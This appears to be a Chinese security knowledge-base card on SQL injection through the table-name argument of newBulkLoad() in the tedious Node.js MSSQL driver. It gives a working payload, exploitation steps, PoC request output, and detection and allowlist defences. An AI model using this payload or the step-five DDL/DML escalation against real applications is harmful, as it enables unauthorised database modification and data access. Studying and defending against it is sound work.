---
id: web-nodejs-tedious-bulkload-table-name-this-table-concat-sqli
title: tedious BulkLoad 表名拼接注入：20.4.2 只转义列名，newBulkLoad() 的 this.table 仍原样拼进 CREATE TABLE，表名 `dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait` 借生成器补的 ( 接住第二张表仍执行第二条语句
type: scenario
domain: web
path: web/nodejs
technique: tedious-bulkload-table-name-this-table-concat-sqli
tags:
- web
- nodejs
- tedious
- sql-injection
- mssql
- tsql
- table-name
- identifier-escape
- bulkload
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: tedious 20.4.2 原文实测表名路径可用；20.4.1 原文称同样可打（表名同为 this.table 原样拼接）；20.4.2 仅修复列名转义，表名未修，原文未给表名路径修复版本
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:38:17+08:00'
  notes: 已对照原文与图 05/07/09/12/23 核对：CVE-2026-150443、tedious 1.3.0–20.4.1 与 20.4.2 修复提交、列名 ] 未转义/]] 转义、表名 this.table 拼接、getTableCreationSql 与 INSERT BULK 多语句批差异、Extended Events 与 allowlist 缓解均一致；表名路径 cve 留空符合原文。
url: /docs/web/nodejs/web-nodejs-tedious-bulkload-table-name-this-table-concat-sqli/
draft: false
kb_aliases:
- tedious 表名注入
- newBulkLoad 表名 SQL 注入
- this.table 拼接注入
- tedious BulkLoad table name injection
- 20.4.2 表名未转义
- 表名拼接 CREATE TABLE 注入
- T-SQL 表名 标识符 注入
- BulkLoad 表名 拼接
---

## 一句话结论

tedious 20.4.2 的 quoteIdentifier() 只把列名里的 `]` 转义成 `]]`，`getTableCreationSql()` 里的 `'CREATE TABLE ' + this.table + '(\n'` 与文档第 416 行「The table name is used as-is」没变；应用把文件名、上传目录、租户 ID、job ID、用户输入的 schema 名传给 `newBulkLoad(table)` 当表名时，表名 payload `dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait` 让原语句以 `CREATE TABLE dbo.imported(x int);` 结束，末尾的 `CREATE TABLE dbo.pwned_table_wait` 正好接住生成器补的 `(`，后面的列定义与最终 `)` 都归第二张表——20.4.2 实测 HTTP 200、约 3.0 秒、`pwned_table_wait` 被建出；20.4.1 同样能打。原文未给表名路径单独分配 CVE。

## 原理

- **表名仍是原样拼接**：20.4.2 源码 `getTableCreationSql()` 第 422 行 `let sql = 'CREATE TABLE ' + this.table + '(\n';`；文档第 416 行写明 `The table name is used as-is (see {@link Connection.newBulkLoad}), while column names are quoted and escaped.`。补丁只改了列名 `quoteIdentifier(c.name)`，表名 `this.table`（`newBulkLoad()` 的第一个参数）一直由调用方字符串拼接。
- **payload 的拼装**：生成器结构为 `'CREATE TABLE ' + this.table + '(\n'` + 列定义 + `'\n)'`。表名 payload `dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait` 代入后：`CREATE TABLE dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait(\n[id] int NOT NULL\n)`——生成器在表名后补的 `(` 正好被 payload 末尾的 `CREATE TABLE dbo.pwned_table_wait` 接住，后面的列定义和最终 `)` 都成为第二张表的内容，整段 SQL 合法并执行第二条语句。
- **与列名路径的关系**：列名路径（CVE-2026-150443）在 20.4.2 已被 `]]` 转义堵住；表名路径不经 `quoteIdentifier`，因此 20.4.2 仍可注入。对只把 CSV 表头交给 `addColumn()`、表名固定的应用，升到 20.4.2 足够；对把文件名/租户名拼进 `newBulkLoad()` 的应用，升级后仍中招。
- **真实来源**：导入任务常用文件名、上传目录、租户 ID 或 job ID 当表名；数据平台把用户输入的 schema 名直接传给驱动；低代码平台让用户填「目标表」。这些场景里表名和列名一样是不可信输入。
- **前提**：应用调用 `newBulkLoad(<不可信字符串>)` 并经 `getTableCreationSql()` 执行。
- **补丁状态**：20.4.2 的文档与源码都保留「表名按原样使用」的契约（第 422 行仍是 `this.table`），原文未给出表名路径的修复版本。

## 触发条件

- 应用使用 tedious BulkLoad API（`newBulkLoad(table, ...)` → `addColumn(...)` → `getTableCreationSql()` → `execSqlBatch()` 或等价入口）。
- `newBulkLoad()` 的表名参数可由攻击者影响（CSV 文件名、上传目录名、租户 ID、job ID、用户输入的 schema/表名等）。
- 受影响版本：原文实测 tedious 20.4.1 与 20.4.2 均可；数据库账号有 CREATE TABLE 权限（第二条语句的具体能力取决于账号权限）。

## 利用步骤

1. 找到把不可信字符串作为 `newBulkLoad(table)` 表名的导入/同步/低代码服务。
2. 构造表名 payload：
   `dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait`
3. 应用生成（20.4.2 实测）：
   ```
   CREATE TABLE dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait(
   [id] int NOT NULL
   )
   ```
4. 观察响应约 3.008 秒、`sys.tables` 出现 `pwned_table_wait`，确认第二条语句执行。
5. 把第二条语句换成 `SELECT ... INTO`、其他 DDL/DML 验证读写范围（受数据库账号权限限制）。

## PoC

原文实测（20.4.2，`app-fixed`；列名正常走 `quoteIdentifier`）：

```
表名 payload：
dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait

HTTP 请求（POST /import）响应：
{"mode":"create-table","createSql":"CREATE TABLE dbo.imported(x int); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_table_wait(\n[id] int NOT NULL\n)","rowCount":0}
HTTP=200 TIME=3.008777
pwned_table_wait
ROWCOUNT=1
```

对照：20.4.2 的列名路径用 `x] nvarchar(100) NULL); ...` 已失效（生成 `[x]]`，第二条语句不执行）；同一条表名路径在 20.4.1 上一样能打。

## 变体与关联

- 列名路径（CVE-2026-150443，20.4.2 已修）见 [[web-nodejs-tedious-bulkload-addcolumn-bracket-identifier-escape-sqli]]。
- 同源未转义点还包括 `insert bulk ` 表名拼接（`getBulkInsertSql()` 的 `'insert bulk ' + this.table + '('`）与 `options.order` 的键（原文防御节要求一并检查是否来自固定映射）；走 `getBulkInsertSql()` 时多条语句同样会被 `Insert bulk cannot be used in a multi-statement batch.` 拒绝，但单条语句/标识符逃逸面仍在。
- 同根因（调用方把不可信标识符交给拼接 SQL 的驱动 API）：MySQL 反引号、标准双引号标识符、其他语言驱动同样需 `]]`/反引号/双引号内部转义。
- 检测与缓解见 [[defense-detection-tedious-bulkload-sqli-xevents-allowlist-detect-mitigate]]。

## 检测与防御

- **应用层（关键）**：表名不能按 20.4.2 的修复就默认安全；`newBulkLoad()` 第一个参数与 `options.order` 键同样按不可信输入处理：allowlist 正则 `/^[A-Za-z_][A-Za-z0-9_]{0,127}$/` 校验，表名尽量固定或映射到内部固定名（如 `import_<jobId>` 生成而非原始文件名/租户输入），不要把原始文件名/租户名/schema 直接传入。
- **数据库权限**：导入账号只给目标库 CREATE TABLE + INSERT，不给 sysadmin/CONTROL SERVER；按导入任务拆账号。
- **检测**：`CREATE TABLE` 语句中出现 `;` 接 `WAITFOR`/`CREATE TABLE`/`SELECT ... INTO`；响应时间出现整秒级延迟；对 `sys.sql_logins` 的查询；应用日志记录原始表名/列名与请求 ID；Extended Events 抓 `WAITFOR`/`sys.sql_logins` 见检测卡。
- **WAF 局限**：payload 是合法 DDL 片段（`CREATE TABLE dbo.imported(x int)`），通用 SQL 注入规则难命中；应用层 allowlist 与最小权限更可靠。
